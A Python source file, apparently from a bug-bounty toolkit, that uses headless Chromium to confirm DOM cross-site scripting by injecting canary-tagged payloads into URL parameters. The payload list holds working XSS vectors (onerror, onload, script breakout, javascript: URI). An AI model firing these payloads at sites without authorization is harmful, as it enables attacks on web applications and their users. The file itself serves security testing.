#!/usr/bin/env python3
# Incorporated under MIT; this combined work is licensed AGPL-3.0.
# Vendored from Rhodawk-AI/rhodawk-bounty-hunter @ ecae7a1 (rhodawk/tools/dom_xss_harness.py).

"""
DOM XSS harness — CONFIRMS client-side JS execution in a real browser.

The rest of the toolkit is confirmation-poor for client-side bugs: reflected-XSS
scanners see a payload echoed in HTML, but they can't tell whether it actually
*executed* — CSP, framework auto-escaping, or a sink that never reaches
`eval`/`innerHTML` all silently neuter it. This drives a headless Chromium
(Playwright), injects a uniquely-tagged payload into each parameter and the URL
fragment, and only reports a finding when the browser fires the payload's canary
(via `alert`/`prompt`/`confirm`, a hooked sink, or a canary marker in the DOM).

That turns "reflected, maybe exploitable" into a proven `[CONFIRMED]` DOM XSS —
and the same run captures a screenshot for the report.

Payload generation, URL construction, and event→finding classification are pure
and unit-tested. Only `run()` imports Playwright and touches a browser, so the
suite (and CI) need no browser installed.

Usage:
  tools/dom_xss_harness.py "https://app.target.com/search?q=test"
  tools/dom_xss_harness.py "https://app.target.com/#name=x" --params q,name,redirect
  tools/dom_xss_harness.py URL --json --shot shots/domxss.png
"""
from __future__ import annotations

import argparse
import glob
import json
import os
import sys
import uuid
from dataclasses import dataclass, asdict
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

USER_AGENT = "rhodawk-bounty-hunter/dom_xss_harness"

CONFIRMED, POSSIBLE = "[CONFIRMED]", "[POSSIBLE]"

# Playwright's revision-table layout under PLAYWRIGHT_BROWSERS_PATH: the
# headless shell (preferred — it is the build Playwright itself uses for
# headless runs) and the full Chromium. `*` is the revision (e.g. 1255); the
# Python client's own pinned revision is deliberately NOT used, so an
# upstream Node Playwright upgrade that changes the installed revision never
# breaks this harness (STRICT SINGLE-CHROMIUM: the binary the image installs
# is the only one anyone may launch). The inner directory name changed across
# Playwright releases (`chrome-linux` → `chrome-linux64` /
# `chrome-headless-shell-linux64`, upstream Chromium's own naming), so both
# eras are covered.
_HEADLESS_SHELL_GLOBS = (
    "chromium_headless_shell-*/chrome-headless-shell-linux64/chrome-headless-shell",
    "chromium_headless_shell-*/chrome-linux/headless_shell",
)
_CHROMIUM_GLOBS = (
    "chromium-*/chrome-linux64/chrome",
    "chromium-*/chrome-linux/chrome",
)


def canary() -> str:
    """A unique, greppable marker so an execution can't be confused with a
    coincidental page string. Kept short — some sinks truncate."""
    return "cbbx" + uuid.uuid4().hex[:10]


@dataclass
class Payload:
    marker: str          # the canary this payload carries
    param: str           # which parameter / injection point it targets
    vector: str          # human label for the sink class it probes
    raw: str             # the payload string itself


def dom_payloads(param: str, marker: str) -> list[Payload]:
    """Pure: a battery of DOM-sink payloads for one injection point, each
    embedding `marker` so execution is unambiguous. Fires the marker through
    the common sinks: inline handler, <script>, <svg onload>, javascript: URI,
    and a broken-tag breakout."""
    js = f"window.__cbbx&&window.__cbbx('{marker}');alert('{marker}')"
    return [
        Payload(marker, param, "img-onerror", f'"><img src=x onerror="{js}">'),
        Payload(marker, param, "svg-onload", f'"><svg onload="{js}">'),
        Payload(marker, param, "script-tag", f"</script><script>{js}</script>"),
        Payload(marker, param, "js-uri", f"javascript:{js}"),
        Payload(marker, param, "attr-breakout", f"' onmouseover='{js}' x='"),
    ]


def _split_fragment_params(fragment: str) -> dict[str, list[str]]:
    return parse_qs(fragment) if fragment and "=" in fragment else {}


def discover_params(url: str) -> list[str]:
    """Pure: parameter names to fuzz — query string + fragment keys."""
    parsed = urlparse(url)
    names = list(parse_qs(parsed.query).keys())
    names += [k for k in _split_fragment_params(parsed.fragment) if k not in names]
    return names


def inject(url: str, param: str, payload: str) -> str:
    """Pure: return `url` with `param` set to `payload`, preserving whether the
    parameter lived in the query string or the fragment (both are DOM sinks)."""
    parsed = urlparse(url)
    frag_params = _split_fragment_params(parsed.fragment)
    if param in frag_params and param not in parse_qs(parsed.query):
        frag_params[param] = [payload]
        new_fragment = urlencode(frag_params, doseq=True)
        return urlunparse(parsed._replace(fragment=new_fragment))
    query = parse_qs(parsed.query)
    query[param] = [payload]
    new_query = urlencode(query, doseq=True)
    return urlunparse(parsed._replace(query=new_query))


@dataclass
class Finding:
    url: str
    param: str
    vector: str
    marker: str
    severity: str
    evidence: str
    screenshot: str = ""


def classify(url: str, payload: Payload, fired_markers: set[str], dom_html: str) -> Finding | None:
    """Pure: decide the verdict for one payload after the browser ran.

    CONFIRMED — the payload's unique marker fired through an execution sink
                (dialog / hooked `window.__cbbx` / console), proving JS ran.
    POSSIBLE  — the marker is present in the DOM but did not execute (reflected
                but likely neutralized by CSP/escaping — still worth a look).
    None      — no trace of the marker; nothing to report.
    """
    if payload.marker in fired_markers:
        return Finding(url, payload.param, payload.vector, payload.marker,
                       CONFIRMED, f"canary {payload.marker} executed via {payload.vector}")
    if payload.marker in (dom_html or ""):
        return Finding(url, payload.param, payload.vector, payload.marker,
                       POSSIBLE, f"canary {payload.marker} reflected but did not execute")
    return None


def resolve_chromium_executable(browsers_path: str | None = None) -> str | None:
    """Pure: resolve the shared Chromium executable from PLAYWRIGHT_BROWSERS_PATH.

    Returns the newest existing `chromium_headless_shell-*/chrome-linux/
    headless_shell` (preferred) or `chromium-*/chrome-linux/chrome` under the
    directory, or None when the path is unset/empty/holds no build. None makes
    the caller fall back to Playwright's own revision lookup, so a developer
    run without the image layout still works when the revisions happen to
    match; with the path set but empty of builds the caller raises
    FileNotFoundError (fail closed — the image promised a browser there).
    """
    root = (browsers_path if browsers_path is not None
            else os.environ.get("PLAYWRIGHT_BROWSERS_PATH") or "").strip()
    if not root or root == "0" or not os.path.isdir(root):
        return None
    for pattern in (*_HEADLESS_SHELL_GLOBS, *_CHROMIUM_GLOBS):
        # Highest revision wins (glob results sort lexically; revision numbers
        # of the same digit count sort correctly, and a mixed-width list is
        # ordered numerically by zero-padding — Playwright revisions grow).
        candidates = sorted(glob.glob(os.path.join(root, pattern)), reverse=True)
        for path in candidates:
            if os.path.isfile(path) and os.access(path, os.X_OK):
                return path
    return None


def _launch_args(in_container: bool | None = None, as_root: bool | None = None) -> list[str]:
    """Container-safe launch flags, applied exactly when they are needed.

    The panel image strips every setuid/setgid binary (`find / -perm /6000
    -exec chmod a-s`), so Chromium's SUID sandbox does not exist there, and
    the validator subprocess runs inside the container (spawned by the Go
    server) — root or unprivileged, with or without userns. `--no-sandbox`
    is therefore required inside a container and refused nowhere else; the
    heuristic covers root (euid 0), any container (/.dockerenv), and an
    explicit operator opt-in. Outside containers with a working userns
    sandbox, no flag is added and Chromium keeps its sandbox.
    `--disable-dev-shm-usage` avoids the small container /dev/shm crashing
    long pages; harmless elsewhere, so it rides only with the sandbox flag.
    """
    if in_container is None:
        in_container = os.path.exists("/.dockerenv")
    if as_root is None:
        as_root = hasattr(os, "geteuid") and os.geteuid() == 0
    forced = os.environ.get("ARTEX_VALIDATOR_NO_SANDBOX", "") == "1"
    if in_container or as_root or forced:
        return ["--no-sandbox", "--disable-dev-shm-usage"]
    return []


def _timeout_budget_ms(timeout_ms: int) -> int:
    """Bound the harness by the validator's own budget (ARTEX_VALIDATOR_TIMEOUT,
    whole seconds, forwarded by the Go caller) — the per-finding timeout can
    never exceed what the whole validation run is allowed to take. Unset or
    unparsable: the finding's timeout stands (the Go side still killpg's the
    whole process group at the deadline)."""
    raw = (os.environ.get("ARTEX_VALIDATOR_TIMEOUT") or "").strip()
    try:
        budget_s = int(raw)
    except ValueError:
        return max(1, timeout_ms)
    if budget_s <= 0:
        return max(1, timeout_ms)
    # Keep headroom for context/screenshot teardown under the process budget.
    return max(1, min(timeout_ms, budget_s * 1000 - 2000))


def run(url: str, params: list[str], timeout_ms: int, shot: str | None) -> list[Finding]:
    """Drive headless Chromium over every (param, payload). Lazy-imports
    Playwright so the pure core above stays importable without a browser."""
    try:
        from playwright.sync_api import sync_playwright  # noqa: WPS433 (lazy on purpose)
    except ImportError as exc:  # pragma: no cover - exercised only without the dep
        raise FileNotFoundError("playwright") from exc

    browsers_path = (os.environ.get("PLAYWRIGHT_BROWSERS_PATH") or "").strip()
    executable = resolve_chromium_executable(browsers_path)
    if browsers_path and executable is None:
        # The image promised a Chromium build under PLAYWRIGHT_BROWSERS_PATH
        # and none is there: fail closed (no silent second download, no
        # revision-lottery fallback).
        raise FileNotFoundError("chromium under " + browsers_path)

    targets = params or discover_params(url)
    if not targets:
        raise ValueError("no parameters to test — pass --params or include ?query/#fragment in the URL")

    page_timeout = _timeout_budget_ms(timeout_ms)
    findings: list[Finding] = []
    with sync_playwright() as pw:
        browser = pw.chromium.launch(headless=True, executable_path=executable,
                                     args=_launch_args())
        for param in targets:
            for payload in dom_payloads(param, canary()):
                fired: set[str] = set()
                ctx = browser.new_context(user_agent=USER_AGENT, ignore_https_errors=True)
                page = ctx.new_page()
                # Hook every execution channel to the payload's canary.
                page.expose_function("__cbbx", lambda m, _f=fired: _f.add(m))
                page.on("dialog", lambda d, _f=fired: (_f.add(d.message), d.dismiss()))
                page.on("console", lambda msg, _f=fired: _f.add(msg.text))
                target_url = inject(url, param, payload.raw)
                try:
                    page.goto(target_url, timeout=page_timeout, wait_until="load")
                    page.wait_for_timeout(400)  # let async sinks fire
                    dom_html = page.content()
                except Exception as exc:  # noqa: BLE001 - a broken nav shouldn't kill the sweep
                    dom_html = ""
                    fired.discard("")  # nothing fired
                    print(f"[!] {param}/{payload.vector}: {type(exc).__name__}", file=sys.stderr)
                finding = classify(target_url, payload, fired, dom_html)
                if finding and finding.severity == CONFIRMED and shot:
                    try:
                        page.screenshot(path=shot)
                        finding.screenshot = shot
                    except Exception:  # noqa: BLE001
                        pass
                if finding:
                    findings.append(finding)
                ctx.close()
        browser.close()
    return findings


def _render(findings: list[Finding], as_json: bool) -> str:
    confirmed = [f for f in findings if f.severity == CONFIRMED]
    if as_json:
        return json.dumps({"confirmed": len(confirmed), "total": len(findings),
                           "findings": [asdict(f) for f in findings]}, indent=2)
    if not findings:
        return "[*] No DOM XSS: no canary reflected or executed."
    lines = [f"[*] {len(confirmed)} CONFIRMED, {len(findings) - len(confirmed)} possible"]
    for f in sorted(findings, key=lambda x: 0 if x.severity == CONFIRMED else 1):
        lines.append(f"    {f.severity} {f.param} via {f.vector}")
        lines.append(f"            {f.url}")
    if confirmed:
        lines.append("")
        lines.append("[+] CONFIRMED = the payload actually executed in-browser. Report-ready.")
    return "\n".join(lines)


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(description="Confirm DOM XSS in a real headless browser.")
    ap.add_argument("url", help="target URL (include ?query and/or #fragment to seed params)")
    ap.add_argument("--params", help="comma-separated parameter names to fuzz")
    ap.add_argument("--timeout", type=int, default=10000, help="per-page navigation timeout ms")
    ap.add_argument("--shot", help="screenshot path for the first CONFIRMED hit")
    ap.add_argument("--json", action="store_true", help="JSON output")
    args = ap.parse_args(argv)

    params = [p.strip() for p in args.params.split(",")] if args.params else []
    try:
        findings = run(args.url, params, args.timeout, args.shot)
    except FileNotFoundError:
        print("[-] Playwright is not installed.\n"
              "    pip install playwright && playwright install chromium",
              file=sys.stderr)
        return 127
    except ValueError as exc:
        print(f"[-] {exc}", file=sys.stderr)
        return 2

    print(_render(findings, args.json))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
